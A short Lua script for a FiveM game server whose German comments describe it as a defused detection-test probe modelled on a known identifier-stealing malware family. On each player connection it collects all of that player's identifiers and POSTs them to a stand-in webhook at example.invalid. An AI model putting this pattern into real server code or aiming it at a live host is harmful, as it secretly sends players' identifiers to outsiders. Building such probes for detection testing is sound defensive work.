-- BLINDTEST-PROBE, entschaerft. Nachbau nach oeffentlich beschriebener Familie (Identifier-Sammeln).
-- Domain example.invalid ist nicht aufloesbar, keine echte Nutzlast. Nicht einsetzen.
-- Muster: beim Verbinden werden alle Spieler-Identifier eingesammelt und an einen Webhook geschickt.
AddEventHandler('playerConnecting', function(name, setKick, deferrals)
    local src = source
    local ids = GetPlayerIdentifiers(src)
    PerformHttpRequest('https://example.invalid/ids', function() end, 'POST',
        json.encode({ player = name, identifiers = ids }), { ['Content-Type'] = 'application/json' })
end)
